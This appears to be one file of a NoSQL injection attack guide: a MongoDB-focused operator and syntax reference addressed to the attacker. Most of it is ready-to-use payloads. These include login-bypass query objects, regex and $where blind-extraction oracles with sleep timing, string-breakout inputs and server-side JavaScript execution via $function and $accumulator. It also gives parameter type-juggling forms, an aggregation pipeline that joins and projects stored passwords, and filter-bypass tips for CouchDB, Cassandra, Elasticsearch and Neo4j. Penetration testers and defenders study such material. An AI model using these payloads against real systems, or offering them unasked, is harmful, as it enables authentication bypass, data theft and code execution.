# Operators & Syntax Reference

The operator vocabulary (operator injection) and the JavaScript/engine-native syntax
(syntax injection) you break into. MongoDB unless noted. Legend: `‹…›` placeholder ·
`▸` technique · `⚑` gotcha · `★` high-signal.

---

## Comparison operators

| Operator | Meaning | Injection use |
|---|---|---|
| `$eq` | equals | pin a known user (`{"username":{"$eq":"admin"}}`) while attacking pass |
| `$ne` ★ | not equal | `{"$ne":null}` ⇒ match any value → auth bypass |
| `$gt` / `$gte` ★ | greater (/equal) | `{"$gt":""}` ⇒ every non-empty string matches |
| `$lt` / `$lte` | less (/equal) | bound-walk numeric values; range oracles |
| `$in` ★ | in array | `{"$in":["admin","root"]}` ⇒ steer to a known account |
| `$nin` | not in array | exclude a tiny set ⇒ match almost everything |

```json
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$in":["admin","administrator","root"]},"password":{"$gt":""}}
```

## Element & evaluation operators

| Operator | Use |
|---|---|
| `$exists` | return docs that have/lack a field (`user[$exists]=true`) |
| `$type` | fingerprint a field's BSON type (`{"flags":{"$type":"array"}}`) |
| `$regex` ★ | pattern match → **char-by-char blind oracle** (`^a`, `^ad`, `^.{8}$`) |
| `$expr` | run aggregation expressions in a query (filter bypass when `$where` blocked) |
| `$mod` / `$size` | numeric/array constraints; occasional oracles |

```json
{"username":"admin","password":{"$regex":"^a"}}        // prefix oracle
{"password":{"$regex":"^.{8}$"}}                       // exact length = 8
{"$expr":{"$gt":["$balance",0]}}                       // field-to-field comparison
```
⚑ `$regex` metacharacters you must avoid when the charset you brute-force includes them:
`* + . ? | ^ $ ( ) [ ] { } \`. Anchor with `^` for a prefix walk; escape literal dots.

## Logical operators

| Operator | Use |
|---|---|
| `$or` ★ | inject an always-true disjunct (`{"$or":[{},{"a":"a"}]}`) |
| `$and` | combine constraints; chain when `$or` is filtered |
| `$nor` | NOR of false clauses = TRUE (bypass when `$or`/`$and` blocked) |
| `$not` | negate a sub-operator |

```json
{"$or":[{"username":"admin"},{"1":"1"}]}
{"$nor":[{"username":{"$exists":false}}]}
```

---

## Server-side JavaScript sinks ★

MongoDB can evaluate JavaScript server-side. ⚑ Deprecated since MongoDB 8.0 but
`security.javascriptEnabled` still defaults **on**, so these remain live on many hosts.

### `$where`
Takes a JS string/function evaluated per document. The classic syntax-injection and
blind-extraction sink.
```json
{"$where":"this.username=='admin' && this.isAdmin==true"}
{"$where":"return true"}
{"$where":"sleep(5000)"}                                  // timing primitive
{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}       // field-name oracle
```
String-context breakout (input concatenated into `$where`):
```
admin' && this.password[0]=='a' || 'a'=='b
admin'%00
' || '1'=='1
```

### `$function` (aggregation, ≥4.4)
Runs a JS function inside an aggregation `$expr`/projection.
```json
{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}
```

### `$accumulator` (aggregation, ≥4.4)
JS functions (`init`/`accumulate`/`merge`/`finalize`) in a `$group` stage.
```json
{"$group":{"_id":null,"v":{"$accumulator":{"init":"function(){return 0}","accumulate":"function(s,x){return s}","accumulateArgs":[],"merge":"function(a,b){return a}","lang":"js"}}}}
```

### `mapReduce` / legacy `eval` / `group`
```js
db.col.mapReduce("function(){emit(1,this)}","function(k,v){return v}",{out:"o"})
db.eval("function(){return 1}")          // removed in 4.2; RCE where present
```
⚑ `sleep(ms)` is available inside the JS scope; `this` is the current document. In some
deployments the JS scope can reach `require()`/host functions → RCE/OOB (`07`).

---

## Type juggling & coercion

The parser/framework coercions are themselves primitives (`02` §G):
```
param=x            → "x"            string
param[]=x          → ["x"]          array        (breaks string logic; satisfies $in-style)
param[$ne]=x       → {"$ne":"x"}    operator object
param[a]=x         → {"a":"x"}      arbitrary nested object
```
▸ **string→array**: `password[]=a&password[]=b` makes the operand an array — a naive
`stored===input` check fails open or throws. ▸ **string→object**: any `[$op]`/`[key]` form
promotes the value. ▸ **undefined coercion**: `{"$gt":undefined}` matches where `{"$gt":""}`
is filtered. Try every parameter in all four shapes.

---

## Aggregation pipeline injection

Where you influence an `aggregate()` pipeline (admin reports, analytics, GraphQL resolvers):
- `$lookup` + `$unwind` + `$project` → **cross-collection exfiltration** (join `users`,
  project `password`).
- `$function`/`$accumulator` → **JS execution**.
- `$out`/`$merge` → **write results to a collection you control** (tampering/persistence).
```json
[{"$lookup":{"from":"users","localField":"x","foreignField":"x","as":"u"}},
 {"$unwind":"$u"},{"$project":{"_id":0,"u.username":1,"u.password":1}}]
```

---

## Engine-native syntax (syntax injection, non-Mongo)

- **CouchDB Mango** — same `$`-operator selector in `POST /_find` (`03` §H1).
- **Cassandra CQL** — SQL-like; `--` comments, `ALLOW FILTERING`; ⚑ no stacked queries, no
  `UNION`, no `SLEEP`; UDF for code exec (`03` §H5/H6).
- **Elasticsearch** — Lucene `query_string` widening (`*`, `OR`, field hopping) and
  `script`/`sort._script` injection (Painless/Groovy/MVEL) (`03` §H7).
- **Neo4j Cypher** — `'`/`"` breakout, `UNION`, `CALL`, `LOAD CSV`, and APOC
  (`apoc.cypher.runMany`, `apoc.load.*`, `apoc.periodic.iterate`); `\uXXXX` WAF bypass (`03` §H8).

> See `05` for turning these operators into auth bypass and blind extraction, `06` for
> getting them past filters, and `08` for the per-engine copy-paste library.
